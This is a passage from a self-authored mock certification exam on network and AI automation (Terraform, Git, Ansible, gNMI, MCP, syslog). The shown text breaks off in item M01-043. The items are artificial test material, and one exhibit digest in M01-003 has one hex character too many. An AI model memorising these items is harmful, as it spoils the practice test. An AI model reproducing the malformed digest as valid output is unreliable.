# AUTOCOR v2 professional practice mock 01

**100 questions | 120 minutes | closed-book practice**

This is an independently authored practice simulation assembled from the project's professional exhibit banks. It is not an official Cisco exam, item-count claim, or passing-score prediction. Exhibits are illustrative; use each question's stated assumptions. All three forms use disjoint source question IDs; if you already studied the bank, these are review items, not unseen questions.

## Instructions

- Start a 120-minute timer. Average pacing: 72 seconds per item; checkpoints Q025 at 30 minutes, Q050 at 60, Q075 at 90.
- Select exactly the number requested by each item. Record answers by question ID, including all letters for multi-select items.
- Score one point per exact correct answer set; no partial credit. Unanswered or extra selections score zero. There is no official pass mark implied.
- Domain mix: Network Automation 30, Infrastructure as Code 30, Operations 20, AI Automation 20. Domains are interleaved and not labeled on individual questions.
- Do not open the separate answer key until completing the timed attempt.

## M01-001

Refer to the exhibit. Assume CML 2.x. A disposable IOS XE node has been stopped after a test. Its saved configuration must be removed before the next test; evidence has already been exported.

```text
Node: r1
State: STOPPED
Saved configuration: present
Next run: clean node state
```

Which lifecycle action is appropriate? (Choose one.)

A. Rename the node.
B. Stop the already stopped node again.
C. Start the node again.
D. Wipe the stopped node before restarting.

## M01-002

Refer to the exhibit. Terraform 1.9, CiscoDevNet/iosxe 1.2.0, and IOS XE 17.15. The transit link is up and the addresses, network types, authentication, and hello/dead timers agree on both routers. OSPF process 40 exists on the Terraform-managed router. The peer's illustrated running configuration belongs to a separate team and must stay unchanged. Both sides currently use a normal area type with differing area IDs.

```hcl
# r01.tf
resource "iosxe_interface_ospf" "transit" {
  type = "GigabitEthernet"
  name = "0/0/0"

  process_ids = [{
    id    = 40
    areas = [{ area_id = "1" }]
  }]
}
```

```text
! r02 running-config excerpt
interface GigabitEthernet0/0/0
 ip address 192.0.2.2 255.255.255.252
 ip ospf 20 area 0
```

Terraform converged, but the adjacent routers do not form an OSPF neighbor relationship. Which proposed change addresses the mismatch shown while preserving the local process assignment? (Choose one.)

A. Set the local process ID to 20 and keep the local area at 1.
B. Keep the Terraform configuration and mark the routing check successful because the resource converged.
C. Set `cost = 20` on r01 and retain area 1 so it agrees with the peer's process number.
D. Change the local area's `area_id` to `"0"`, keep local process 40, and verify the adjacency after the approved apply.

## M01-003

Refer to the exhibit. Terraform 1.9 and CiscoDevNet/iosxe 1.2.0 are pinned. The pipeline produces a plan to rename an existing VLAN. The approved, immutable deployment job can verify the exact SHA-256 of the binary plan against a trusted approval record. The production policy requires reviewers to approve the exact actions applied, and Terraform reports any stale plan at apply time.

```console
$ terraform plan -out=access.tfplan
  # iosxe_vlan.access will be updated in-place
  ~ resource "iosxe_vlan" "access" {
      ~ name    = "USERS" -> "STAFF"
        vlan_id = 210
    }
Plan: 0 to add, 1 to change, 0 to destroy.

$ sha256sum access.tfplan
8d5bd5409292f4d1859bb0e97c17abc9c7ced7fdaa18d3cfc75490caa5d31bf31  access.tfplan
```

Which two actions satisfy the plan-handling policy? (Choose two.)

A. Restrict access to the binary plan and bind the approval to its digest.
B. Run `terraform apply -auto-approve` without a filename because the working tree still contains the approved VLAN name.
C. Publish the binary plan to a public build-artifact URL because Terraform redacts sensitive CLI fields.
D. Verify the original digest, generate a new binary plan, and immediately apply that new file under the original approval.
E. Verify the approved digest in the deploy job, then run `terraform apply access.tfplan`; return for a fresh plan and approval if Terraform rejects it as stale.

## M01-004

Refer to the exhibit. Assume YANG 1.1 and RFC 7951. The server accepts configuration writes only. Both leaves are implemented.

```yang
container port {
  leaf description { type string; }
  leaf oper-up { config false; type boolean; }
}
```

Which member may be included in a configuration write to port? (Choose one.)

A. description only
B. Both leaves
C. oper-up only
D. Neither leaf

## M01-005

Refer to the exhibit. An NGINX 1.26 TLS 1.3 listener fronts an automation API. A test client trusts the API server CA and verifies the endpoint identity. The automation client certificates are issued by the separate CA in `clients-ca.pem`. The requirement is to admit only clients that prove possession of a private key for an accepted client certificate through TLS client authentication.

**Listener configuration excerpt**

```nginx
server {
    listen 443 ssl;
    server_name inventory.example.net;
    ssl_protocols TLSv1.3;
    ssl_certificate /etc/nginx/tls/server-chain.pem;
    ssl_certificate_key /etc/nginx/tls/server.key;
    ssl_client_certificate /etc/nginx/tls/clients-ca.pem;
    ssl_verify_client optional;
}
```

Which change makes certificate authentication mandatory for incoming clients? (Choose one.)

A. Set `ssl_verify_client optional_no_ca;`.
B. Keep `ssl_verify_client optional;` and shorten the TLS session timeout.
C. Set `ssl_verify_client on;` and keep the configured client CA.
D. Replace `ssl_certificate` with the client CA certificate.

## M01-006

Refer to the exhibit. An isolated build runner uses Python 3.12 and pip 24.3 to install approved artifacts for an inventory tool. The requirements below are the complete set for this runner. Assume the first artifact matches its approved SHA-256, `certifi` is available for the selected version, and the illustrated digest is a stand-in for a real approved digest.

```text
# requirements.txt
idna==3.10 --hash=sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
certifi==2024.8.30

# runner command
python -m pip install --require-hashes -r requirements.txt
```

Which change meets the integrity requirement and lets the installation proceed? (Choose one.)

A. Use `--no-deps` while keeping the explicit unhashed `certifi` requirement.
B. Drop `--require-hashes` while leaving the hash on `idna`.
C. Replace the `certifi` requirement with `certifi>=2024.8.30` and put its version in a build log.
D. Add a SHA-256 hash for the approved `certifi` distribution and keep both requirements pinned and hash-checked.

## M01-007

Refer to the exhibit. A team evaluates synthesized incident reports using fixture contract 2.0. Each material claim must be supported by the evidence returned in the run, and candidate causes may be reported separately as hypotheses. Assume these are the only observations for this switch and BGP peer.

```yaml
observations:
  - {id: e1, peer: "192.0.2.2", bgp_state: Idle}
  - {id: e2, peer: "192.0.2.2", transport_event: "TCP retransmissions observed"}
assistant_report:
  - {claim: "The BGP session was Idle.", citations: [e1]}
  - {claim: "A firewall rule caused the outage.", citations: [e2]}
```

How should the groundedness grader score these two claims? (Choose one.)

A. Both unsupported because none of the evidence identifies the root cause.
B. The Idle state is supported. The firewall diagnosis is unsupported as a factual cause and would need to be qualified or backed by more evidence.
C. Both supported because all cited IDs exist in the fixture.
D. The firewall diagnosis is supported because TCP retransmissions occurred, but the session state cannot be inferred.

## M01-008

Refer to the exhibit. Git 2.43, branch `main` is shared and the working tree is clean. The merge introduced an ACL that failed an operational check. A later commit delivered independent inventory changes. Reversal must preserve those inventory changes and retain shared history. Assume the revert applies without conflicts.

```console
$ git log -3 --format='%h %s' --first-parent
f5d20fa Add active-site inventory
c2e4a6a Merge proposed ACL
884c01e Update DNS resolver list
$ git rev-list --parents -n 1 c2e4a6a
c2e4a6a9c191afdbf3955d16cccaf170af1af607 884c01e187ef990a52cb5f78f2d9fbbd1bdd2099 f4c1f7f098bc7ccb18796621f4bac28dd0f77d2d
```

Which command creates the intended reversal from the current HEAD? (Choose one.)

A. `git revert c2e4a6a`
B. `git revert -m 2 c2e4a6a`
C. `git revert -m 1 c2e4a6a`
D. `git revert f5d20fa`

## M01-009

Refer to the exhibit. A FastMCP 2.12 read-only tool returns health data to an assistant session. The requester needs only the number of down ports at the authorized site. Policy prohibits sending interface descriptions, addresses or credentials to the model. The data below are synthetic.

```json
{
  "site": "north",
  "revision": "scan-104",
  "complete": true,
  "interfaces": [
    {"name":"Gi1", "state":"down", "description":"tenant link"},
    {"name":"Gi2", "state":"up", "description":"transit"}
  ]
}
```

Which server-side response contract satisfies the request and the privacy policy? (Choose one.)

A. Return the exact source payload to the model and request that descriptions be omitted from its final answer.
B. Ask the model to filter the full result client-side before requesting an aggregate.
C. Compute the authorized aggregate at the tool boundary and return down_count: 1 with site, revision and completeness metadata.
D. Change each description to a hash and send every interface record to the model.

## M01-010

Refer to the exhibit. Assume Python 3.12. The goal is to test intended command generation without opening any connection or using global device state.

```python
def deploy(conn, desired):
    observed = conn.get_vlan_ids()
    for vid in sorted(set(desired) - set(observed)):
        conn.send_config(f"vlan {vid}")
```

Which refactor best separates intent from transport? (Choose one.)

A. Mock print while leaving all network calls in plan.
B. Move conn into a module-level variable.
C. Cache conn.get_vlan_ids() globally.
D. Define plan(desired, observed) returning a list of commands; let deploy retrieve state and execute that list.

## M01-011

Refer to the exhibit. GitLab 17.11 using disposable Docker executors. The renderer produces `out/intent.json` successfully, and the artifact browser confirms the current job uploaded it. The linter needs no input artifact. Prevalidation must wait for both jobs but download artifacts only from render.

```yaml
# .gitlab-ci.yml excerpt
render:
  stage: build
  script: ["./render.sh out/intent.json"]
  artifacts:
    paths: ["out/intent.json"]
lint:
  stage: build
  script: ["./lint.sh"]
prevalidate:
  stage: test
  needs:
    - lint
  script: ["./prevalidate.sh out/intent.json"]
```

```text
./prevalidate.sh: out/intent.json: No such file or directory
ERROR: Job failed: exit code 1
```

Which replacement for `prevalidate.needs` meets both requirements on a fresh runner? (Choose one.)

A. List only `render` with `artifacts: true`.
B. List only `lint` and add `out/intent.json` to `prevalidate`'s own artifact paths.
C. List `render` with `artifacts: true` and `lint` with `artifacts: false`.
D. List `render` with `artifacts: false` and `lint` with `artifacts: true`.

## M01-012

Refer to the exhibit. Assume pyATS/Genie 24.x. The connected device supports a Genie parser for show interfaces. The application requires structured interface data, not manual parsing of terminal text.

```python
from genie.testbed import load

tb = load("testbed.yaml")
dev = tb.devices["r1"]
dev.connect()
raw = dev.execute("show interfaces")
```

Which expression obtains the structured result from the supported parser? (Choose one.)

A. dev.connect('show interfaces')
B. str(raw)
C. tb.devices.keys()
D. dev.parse('show interfaces')

## M01-013

Refer to the exhibit. Ansible core 2.19. A controller-side preflight utility returns zero for success, one for an existing reservation, and other nonzero values for errors. The reservation is a prerequisite for switch deployment.

```yaml
- hosts: localhost
  gather_facts: false
  tasks:
    - name: Reserve change slot
      ansible.builtin.command: /opt/lab/reserve-slot
      register: probe
      changed_when: probe.rc == 0
      failed_when: probe.rc != 0 and 'already exists' not in probe.stderr
    - name: Authorize deployment
      ansible.builtin.debug:
        msg: Reservation accepted
```

Illustrative utility result:
```json
{"rc": 3, "stdout": "", "stderr": "permission denied: already exists check unavailable"}
```

Which replacement for failed_when rejects this error while accepting only the documented success and existing-reservation exit codes? (Choose one.)

A. failed_when: probe.rc not in [0, 1]
B. failed_when: probe.stderr == ''
C. failed_when: probe.rc != 0 and probe.rc != 3
D. failed_when: probe.rc == 1

## M01-014

Refer to the exhibit. A pipeline receives RFC 5424 messages. The incident rule must page for severity Error and more urgent from any facility. Assume the receiver exposes each message's valid leading PRI value as `priority`. These two example messages have different facilities.

**Syslog datagrams**

```text
<187>1 2026-12-11T09:14:00Z edge01 optics 277 LINK - Optical receiver failure
<30>1 2026-12-11T09:14:01Z edge01 inventory 341 DONE - Inventory poll completed
```

Which predicate selects the first message and excludes the second for the correct reason across all facilities? (Choose one.)

A. `priority <= 3`
B. `priority % 8 >= 3`
C. `priority % 8 <= 3`
D. `priority // 8 <= 3`

## M01-015

Refer to the exhibit. Assume CML 2.x. The deployment target is a virtual IOS XE router. The engineer reused interface intent from a physical platform; the test topology's link labels and authenticated device output are shown.

```text
Approved virtual link: r1 GigabitEthernet2 <-> r2 GigabitEthernet2
Physical intent: GigabitEthernet1/0/48
r1# show ip interface brief
Interface              IP-Address      Status  Protocol
GigabitEthernet1       192.0.2.11      up      up
GigabitEthernet2       unassigned      up      up
```

Which action preserves the test intent without assuming physical interface numbering? (Choose one.)

A. Map the approved virtual link to GigabitEthernet2 and regenerate/validate the candidate.
B. Configure every discovered interface with the same point-to-point address.
C. Keep GigabitEthernet1/0/48 because the operating-system family is the same.
D. Use GigabitEthernet1 because it appears first.

## M01-016

Refer to the exhibit. Ansible core 2.19. A controller-side validation utility reports failure either through a nonzero exit code or an ERROR marker in stdout. Both conditions independently prohibit deployment.

```yaml
- name: Validate generated ACL
  ansible.builtin.command: /opt/lab/check-acl
  register: result
  changed_when: false
  failed_when:
    - result.rc != 0
    - "'ERROR' in result.stdout"
```

Illustrative utility result:
```json
{"rc": 2, "stdout": "validation incomplete", "stderr": ""}
```

Which two statements are correct? (Choose two.)

A. Replacing the list with failed_when: result.rc != 0 or 'ERROR' in result.stdout enforces the stated policy.
B. The current task is not marked failed by these conditions.
C. The current task fails because a list of conditions is evaluated with OR.
D. Setting ignore_errors: true enforces the stated policy.
E. Removing changed_when makes the failure conditions use OR.

## M01-017

Refer to the exhibit. Assume GitLab 17.11; an authorized build produces rendered bytes and a manifest. An attacker can modify both in transit, but cannot sign with the trusted build key.

```json
{"commit":"8b7a3c1","artifact":"intent.json","sha256":"<digest>","signature":null}
```

Which two controls establish integrity and provenance against this threat? (Choose two.)

A. Compare the artifact digest to the value in a verified signed manifest.
B. Verify the manifest signature against an independently trusted build identity.
C. Accept any digest stored beside the artifact.
D. Trust the manifest because the commit string has seven characters.

## M01-018

Refer to the exhibit. Assume MCP revision 2025-06-18. Initialization completed and the tool read_interface was discovered. The tool expects a string name argument. JSON-RPC request ID 17 is unused.

```json
{"name":"read_interface","inputSchema":{"type":"object","properties":{"name":{"type":"string"}},"required":["name"]}}
```

Which request invokes the discovered tool? (Choose one.)

A. {"jsonrpc":"2.0","method":"tools/call","params":{"name":"read_interface","arguments":{"name":"Gi1"}}}
B. {"jsonrpc":"2.0","id":17,"method":"tools/call","params":{"name":"read_interface","arguments":{"name":"Gi1"}}}
C. {"jsonrpc":"2.0","id":17,"method":"tools/list","params":{"name":"Gi1"}}
D. {"jsonrpc":"2.0","id":17,"method":"read_interface","params":{"name":"Gi1"}}

## M01-019

Refer to the exhibit. Python 3.12, Requests 2.32 and Webex REST API v1. A moderation tool is authorized to remove its own bot’s test message. It calls Delete a Message and receives the illustrative, complete status and header excerpt below. A job wrapper currently marks this deletion as failed when an exception occurs.

```python
def delete_message(session, message_id):
    response = session.delete(
        f"https://webexapis.com/v1/messages/{message_id}",
        timeout=5,
    )
    response.raise_for_status()
    return {"deleted": response.json()["id"]}

# DELETE /v1/messages/Y2lzY29zcGFyazovL21lc3NhZ2VzLzQz
# HTTP/1.1 204 No Content
# Trackingid: ROUTER_01_example
```

Which change makes the wrapper report the observed response correctly? (Choose one.)

A. Add `Accept: application/json` and require the server to return the deleted object.
B. Retry the deletion until the same endpoint returns HTTP 200 and a JSON document.
C. Handle 204 as a successful deletion with no response document and return the requested ID from local context.
D. Parse the empty body as an empty JSON object and require a response `id`.

## M01-020

Refer to the exhibit. A team is diagnosing a change in evaluator 1.4 scores. The system had previously used a local model and replayed network fixtures, but the manifest below does not pin their contents. The team wants a reproducible comparison, with uncertainty reported for any nondeterministic outputs.

```yaml
# recorded-manifest.yaml
model: assistant:latest
prompt: prompts/inventory.md
tool_schema: schemas/read-tools.json
fixtures: fixtures/current
grader: main
sampling: default
```

Which change gives a second reviewer the inputs needed to reproduce the evaluation configuration and separate model changes from fixture or grader changes? (Choose one.)

A. Resolve and record immutable model, prompt, tool schema, fixture and grader versions or digests, store explicit sampling settings and runtime dependencies, and retain sanitized run outputs.
B. Pin the application source branch name and continue resolving model and fixtures from moving aliases.
C. Set temperature to zero while keeping the mutable model, fixtures and grader references.
D. Save only the aggregate score and wall-clock duration of the original run.

## M01-021

Refer to the exhibit. Assume RFC 5424. The collector decodes PRI into facility and severity. Routing policy sends every local7 message, regardless of severity, to the network audit index. It sends severity 3 or more urgent messages from any facility to the alert index.

```text
Event  PRI  Facility  Severity
e1     187  local7    3
e2     190  local7    6
e3     179  local6    3
e4     182  local6    6
```

Which two events go to the network audit index? (Choose two.)

A. e2
B. e1
C. e3
D. e4

## M01-022

Refer to the exhibit. The approved low-code platform has a scheduled trigger, managed credentials, run-level auditing, and documented export/import of workflow definitions. Its Cisco Meraki Dashboard v1 connector can follow all result pages and surface any request failure. The operations team already maintains this platform and wants the lowest ongoing maintenance for this read-only report.

```yaml
# Daily report acceptance fixture
schedule: "15 06 * * *"
source:
  operation: getOrganizationDevices
  organization_scope: branch-operations
  require_all_pages: true
publish:
  destination: inventory-reports
  on_incomplete_discovery: fail_run
audit:
  retain_run_status: true
```

Which approach meets the acceptance fixture with the stated operational constraints? (Choose one.)

A. Schedule a custom collector on each branch switch and aggregate local output at a central server.
B. Build and operate a new Terraform provider that models each report row as a managed resource.
C. Configure the approved connector workflow with its managed credential, test pagination and failure behavior, and export the versioned workflow definition.
D. Publish every returned page immediately and rely on an operator to recognize partial reports.

## M01-023

Refer to the exhibit. A generated IOS XE 17.15 change has not yet executed. The approved recovery objective is restoration of the previous interface description.

```json
{
  "target": "Gi1/0/7",
  "before": {
    "description": "UPLINK-A"
  },
  "proposed": {
    "description": "UPLINK-B"
  },
  "rollback": {
    "description": null
  }
}
```

Which revision makes the rollback plan consistent with the objective? (Choose one.)

A. Apply UPLINK-B twice.
B. Restore UPLINK-A and verify the resulting description.
C. Remove the description.
D. Reload the switch without checking saved configuration.

## M01-024

Refer to the exhibit. Compose v2 runs two independent projects on one Docker Engine. An administrator has already created the bridge network shared-telemetry. Only the collector and dashboard should join it; each project's other services must remain on its default network.

```yaml
# collector project's compose.yaml
services:
  collector:
    image: local/collector:1.0
  database:
    image: postgres:16
# dashboard project has dashboard and cache services
```

Which configuration strategy satisfies the requirement? (Choose one.)

A. In both projects declare a network with external: true and name: shared-telemetry; attach only collector or dashboard to it in addition to default.
B. Publish all service ports on the host and leave both projects on their default networks.
C. Set network_mode: host on both projects' services.
D. Declare a nonexternal network called shared-telemetry in both projects and attach every service.

## M01-025

Refer to the exhibit. Assume CML 2.x. Two concurrent CI jobs require independent router configuration and lifecycle ownership. Lab names are display labels; each created lab receives its own unique ID. Both jobs are authorized to create disposable labs.

```text
Pipeline 501: lab_id=L501, label=ospf-test
Pipeline 502: lab_id=L502, label=ospf-test
Cleanup input currently uses label=ospf-test
Policy: a job may remove only its own lab
```

Which change satisfies the isolation and cleanup requirement? (Choose one.)

A. Share L501 and reset its routers before each job.
B. Have each job persist its returned lab ID and use that ID for all lifecycle actions, including cleanup.
C. Delete every lab labelled ospf-test after either job finishes.
D. Select the first lab with label ospf-test.

## M01-026

Refer to the exhibit. Cisco Catalyst SD-WAN Manager 20.12 with token-based authentication protection enabled. This Manager requires the session token on its inventory route. A Python Requests session authenticated through `/j_security_check`; it retained the JSESSIONID. The controller has already granted the account read rights. The exhibit is an illustrative HTTP trace with redacted values.

```http
POST /j_security_check HTTP/1.1
Content-Type: application/x-www-form-urlencoded

j_username=%5Bredacted%5D&j_password=%5Bredacted%5D

HTTP/1.1 200 OK
Set-Cookie: JSESSIONID=[redacted]; Secure; HttpOnly

GET /dataservice/device HTTP/1.1
Cookie: JSESSIONID=[redacted]

HTTP/1.1 403 Forbidden
Content-Type: text/plain

CSRF token missing
```

Which authentication step completes the current session for this Manager? (Choose one.)

A. Copy the cookie value directly into `X-XSRF-TOKEN` without requesting the token.
B. Request a token in a separate fresh session with no cookie and attach it to the current session.
C. Make `GET /dataservice/client/token` using the authenticated session, then send the returned value in `X-XSRF-TOKEN` on the protected request in that session.
D. Convert the original login form values to Basic authentication on `/dataservice/device` and omit the session.

## M01-027

Refer to the exhibit. The application uses JSON Schema Draft 2020-12 to validate read-only inventory tool arguments. The authenticated caller has access to site north only. Device lookup is otherwise side-effect free, yet the inventory contains restricted addresses.

```json
{
  "schema": {
    "type": "object",
    "properties": {"site": {"type": "string"}, "id": {"type": "string"}},
    "required": ["site", "id"],
    "additionalProperties": false
  },
  "model_arguments": {"site": "south", "id": "edge-02"},
  "verified_caller_scope": {"read_sites": ["north"]}
}
```

What should the dispatcher do before obtaining the record? (Choose one.)

A. Allow it because the result is read-only.
B. Allow the schema-valid call, then mask the address while preserving all other fields.
C. Deny the call using verified caller scope before retrieving data.
D. Rewrite site to north, keep the south ID and fetch the matching north record if present.

## M01-028

Refer to the exhibit. Assume Linux runner, curl 8.x, controller endpoint uses HTTPS. The certificate is issued by a private CA. Assume DNS is correct and the TCP connection is established as shown.

```console
$ ping -c 1 controller.example.net
1 packets transmitted, 1 received
$ curl -v https://controller.example.net/api/status
* Connected to controller.example.net port 443
* SSL certificate problem: unable to get local issuer certificate
```

Which conclusion is supported? (Choose one.)

A. The controller TCP port is blocked.
B. IP and TCP connectivity succeeded; investigate the TLS trust chain before diagnosing HTTP authentication.
C. The API credentials were rejected with HTTP 401.
D. The controller is unreachable at the IP layer.

## M01-029

Refer to the exhibit. Terraform 1.9 and a fictional network provider. The engineering objective is to manage the configured interface description and observe the negotiated line rate. The transceiver and remote peer determine the negotiated rate. The two entries from `terraform providers schema -json` are the entire attribute definitions relevant to this decision.

```json
{
  "description": {
    "type": "string",
    "optional": true
  },
  "negotiated_speed_mbps": {
    "type": "number",
    "computed": true
  }
}
```

```hcl
# main.tf excerpt
resource "example_interface" "uplink" {
  device_id             = "edge01"
  name                  = "Ethernet1"
  description           = "Transit"
  negotiated_speed_mbps = 10000
}
```

Which change makes the configuration valid while preserving both the managed description and visibility into the line rate? (Choose one.)

A. Keep the rate assignment and add it to `lifecycle.ignore_changes`.
B. Delete the description and leave the rate assignment as the only managed interface setting.
C. Move the rate value to a local variable and assign that variable to the same resource attribute.
D. Keep the description, remove the rate assignment, and expose `example_interface.uplink.negotiated_speed_mbps` in an output.

## M01-030

Refer to the exhibit. Assume Git 2.43. Main received a squash merge of feature. The feature branch was not rebased, and both branches have since changed. Commit IDs and graph are illustrative.

```text
          F1---F2---F3  feature
         /
B-------+---S----M     main
S: squash of F1 and F2; single parent B
F3 and M: later edits
```

Why can a subsequent ordinary merge of feature revisit earlier changes? (Choose one.)

A. Squash commits have no parent.
B. The squash copied content but did not record F1/F2 as merge ancestry, so the merge base remains B.
C. Git automatically rewrites F1 and F2 as ancestors of S.
D. Every merge always uses the tip of main as the merge base.

## M01-031

Refer to the exhibit. Assume An agent workflow has read-only access to a live controller. A cached observation and a newer tool observation disagree. Policy allows claims about current state only when the observation is sufficiently fresh and source identity matches.

```json
{"requested_device":17,"cached":{"device":17,"timestamp":"09:00Z","state":"up"},"live":{"device":17,"timestamp":"09:58Z","state":"down"},"now":"10:00Z","max_age_minutes":5}
```

What current-state report is justified? (Choose one.)

A. Unknown because any historical disagreement invalidates fresh observations.
B. DOWN as observed at 09:58Z; retain the prior UP record as historical evidence, not current state.
C. Both up and down simultaneously.
D. UP because the cached record was used during planning.

## M01-032

Refer to the exhibit. Assume MCP revision 2025-06-18. An offline grader compares the first proposed tool call with one acceptable reference per fixture. Exact tool name and normalized arguments must both match. All three targets are synthetic.

```json
[
  {"expected":{"name":"read_device","id":17},"actual":{"name":"read_device","id":17}},
  {"expected":{"name":"read_device","id":21},"actual":{"name":"read_device","id":12}},
  {"expected":{"name":"read_routes","id":17},"actual":{"name":"read_device","id":17}}
]
```

What is the exact action-match accuracy for these three fixtures? (Choose one.)

A. 66.7%, because two tool names match.
B. 0%, because the traces have no final natural-language answers.
C. 33.3%, because only the first call matches both name and arguments.
D. 100%, because all calls contain a device ID.

## M01-033

Refer to the exhibit. Docker Engine 27 and Compose v2 run a renderer. The image contains /app/templates/base.j2. The host directory ./overrides exists but is empty. The renderer must retain the image templates and read optional overrides from /app/overrides.

```yaml
services:
  renderer:
    image: local/renderer:1.0
    volumes:
      - ./overrides:/app/templates:ro
```

```console
$ docker compose run --rm renderer ls -A /app/templates
```

The illustrated command produces no entries. Which change meets the requirement? (Choose one.)

A. Rebuild the image with the same template files and retain the mount.
B. Change the mount target to /app/overrides and recreate the container.
C. Add a depends_on entry for the renderer.
D. Remove the :ro suffix.

## M01-034

Refer to the exhibit. Assume gNMI 0.10. An ON_CHANGE subscription for interface status is supported, with suppress_redundant and heartbeat_interval behavior as specified by the target. The collector must distinguish an unchanged state from a broken stream. It receives initial UP at t=0, and the link remains UP.

```text
Subscription A: ON_CHANGE, heartbeat_interval=0
Subscription B: ON_CHANGE, heartbeat_interval=30 s
Collector freshness threshold: 45 s
No transport failure; state never changes
```

Which subscription allows periodic state confirmation without switching to fixed-rate SAMPLE mode? (Choose one.)

A. A, because the initial update proves permanent freshness.
B. B, because the heartbeat requests periodic updates even without a value change.
C. A, because heartbeat intervals apply only to transport reconnects.
D. Neither; ON_CHANGE cannot support heartbeat updates.

## M01-035

Refer to the exhibit. An inventory collector must validate that a new IOS XE adapter can subscribe to a specific counter. Assume gNMI 0.10.0, the listed model is installed, and the collector can decode JSON_IETF. The two blocks are illustrative Protobuf text-format excerpts from the same target.

**Capabilities response**

```protobuf
supported_models {
  name: "openconfig-interfaces"
  organization: "OpenConfig working group"
}
supported_encodings: JSON_IETF
gNMI_version: "0.10.0"
```

**Proposed Subscribe request**

```protobuf
subscribe {
  subscription {
    path {
      elem { name: "interfaces" }
      elem { name: "interface" key { key: "name" value: "Ethernet1" } }
      elem { name: "state" }
      elem { name: "counters" }
      elem { name: "in-discards" }
    }
    mode: SAMPLE
    sample_interval: 10000000000
  }
  mode: STREAM
  encoding: JSON_IETF
}
```

Which evidence is sufficient to mark this target's counter subscription supported for the tested interface? (Choose one.)

A. The list of encodings proves that the target supports the counter at the configured sample interval.
B. The test receives a decodable update for this exact path from a Subscribe RPC using the proposed encoding and interval.
C. The supported model and protocol version alone establish that all leaves in the model are accepted.
D. A successful Get on the interface's `state/name` leaf establishes that the proposed Subscribe succeeds.

## M01-036

Refer to the exhibit. A fictional version 2 controller adapter conforms to HTTP semantics and documents a same-origin task reference. Its task state moves from `queued` to `running`, followed by `succeeded` or `failed`. A successful task reports that the controller finished processing; the change window requires independent device readback. The approved change uses the following illustrative exchange.

```http
POST /v2/site-jobs HTTP/1.1
Host: orchestration.example.net
Content-Type: application/json

{"siteId":"branch17","profile":"access-v2"}

HTTP/1.1 202 Accepted
Location: /v2/tasks/9781
Content-Type: application/json

{"state":"queued","taskId":"9781"}
```

Which two client behaviors are necessary to support a final success claim? (Choose two.)

A. Treat timeout waiting for a terminal state as evidence that no configuration was applied.
B. Mark the change complete because 202 is a successful HTTP class.
C. Resend the original POST if the first task poll reports `queued`.
D. After successful processing, verify that the approved state is visible through the independent readback.
E. Poll the documented task resource within a deadline and require its terminal success state.

## M01-037

Refer to the exhibit. Assume Git 2.43. The index contains the reviewed VLAN change; a later unstaged edit is unwanted. No other files need modification.

```console
$ git status --short
MM vlans.yml
$ git diff --cached -- vlans.yml
-  name: OLD
+  name: USERS
$ git diff -- vlans.yml
-  name: USERS
+  name: TEMP
```

Which command restores the reviewed working-tree version without changing the index? (Choose one.)

A. git reset HEAD -- vlans.yml
B. git checkout HEAD -- vlans.yml
C. git checkout --ours -- vlans.yml
D. git checkout -- vlans.yml

## M01-038

Refer to the exhibit. Assume Python 3.12. The ACL renderer must process distinct positive integer sequence numbers in ascending numeric order. The input uses JSON string keys.

```python
rules = {"100": "deny ip any any", "20": "permit ip 192.0.2.0 0.0.0.255 any", "5": "remark approved"}
for seq in sorted(rules):
    print(seq, rules[seq])
```

Which change produces the intended order without changing the dictionary's key types? (Choose one.)

A. sorted(rules, key=int)
B. sorted(rules.values())
C. sorted(rules, reverse=True)
D. sorted(int(x) for x in rules), with the original rules[seq] lookup unchanged

## M01-039

Refer to the exhibit. Python 3.12. A change planner must detect missing OSPF neighbors on each router independently. Router IDs can repeat across isolated routing domains. All observations are complete.

```python
expected = {"edge-a": {"10.0.0.1", "10.0.0.2"},
            "edge-b": {"10.0.0.1"}}
observed = {"edge-a": {"10.0.0.2"},
            "edge-b": {"10.0.0.1"}}
missing = set().union(*expected.values()) - set().union(*observed.values())
print(missing)
```

Which two statements explain the defect and its correction? (Choose two.)

A. The output contains 10.0.0.1 because edge-a lacks it.
B. The output is an empty set because the observation on edge-b masks the missing adjacency on edge-a.
C. Comparing expected and observed sets separately for each router preserves the required scope.
D. Sorting both global unions before comparison restores router identity.
E. Replacing subtraction with symmetric difference on the two global unions detects the missing adjacency.

## M01-040

Refer to the exhibit. YAML 1.2.2 and RFC 7951. An intent converter must reject ambiguous input before converting it to JSON. The two values below represent competing VLAN requests.

```yaml
interface:
  name: Ethernet1/1
  vlan: 120
  vlan: 220
```

Which preprocessing policy preserves the integrity of the intent? (Choose one.)

A. Convert both values into an array automatically.
B. Reject duplicate mapping keys before schema validation.
C. Always keep the first value.
D. Always keep the last value.

## M01-041

Refer to the exhibit. A deployment agent version 1.0 must report verified outcomes. The controller provides these illustrative results; no further writes are approved.

```json
{
  "targets": [
    {
      "id": "a",
      "write": "ok",
      "readback": "desired"
    },
    {
      "id": "b",
      "write": "timeout",
      "readback": "unavailable"
    },
    {
      "id": "c",
      "write": "rejected",
      "readback": "original"
    }
  ]
}
```

Which report correctly distinguishes the three outcomes? (Choose one.)

A. a and b verified changed; c unknown.
B. Retry every target and report success.
C. All three failed.
D. a verified changed; b unknown; c verified original; request approval before recovery writes.

## M01-042

Refer to the exhibit. Python 3.12, Requests 2.32.x. A fictional controller documents that next is either an origin-relative path or null. Empty intermediate pages are permitted. The collector already rejects repeated URLs and cross-origin redirects, and has a fixed request budget.

```python
url = "https://controller.example/devices?page=1"
while url is not None:
    page = checked_get(url).json()
    if not page["items"]:
        break
    inventory.extend(page["items"])
    url = checked_next(url, page["next"])
```

Illustrative responses:
```json
{"items": [], "next": "/devices?page=2"}
```
```json
{"items": [{"id": "edge-01"}], "next": null}
```

Assume checked_next validates the documented path and returns None for null. Which modification preserves complete discovery without weakening the existing safeguards? (Choose one.)

A. Replace checked_next with unconditional string concatenation of the origin and next.
B. Terminate when the number of returned items is below the requested page size.
C. Retry the same URL whenever items is empty until a nonempty response arrives.
D. Remove the empty-items break and retain checked_next as the termination mechanism.

## M01-043

Refer to the exhibit. Terraform 1.9 uses the fictional `example_acl_binding` resource to attach an approved policy to two branch interfaces. The provider can read the actual attachments. The approved plan has already been applied once, and no operator is making concurrent changes. This terminal output is illustrative.

```console
$ terraform apply rollout.tfplan
example_acl_binding.egress["br01"]: Creation complete after 3s [id=br01:Gi0/1:out]
example_acl_binding.egress["br02"]: Creating...
Error: timeout waiting for controller acknowledgment
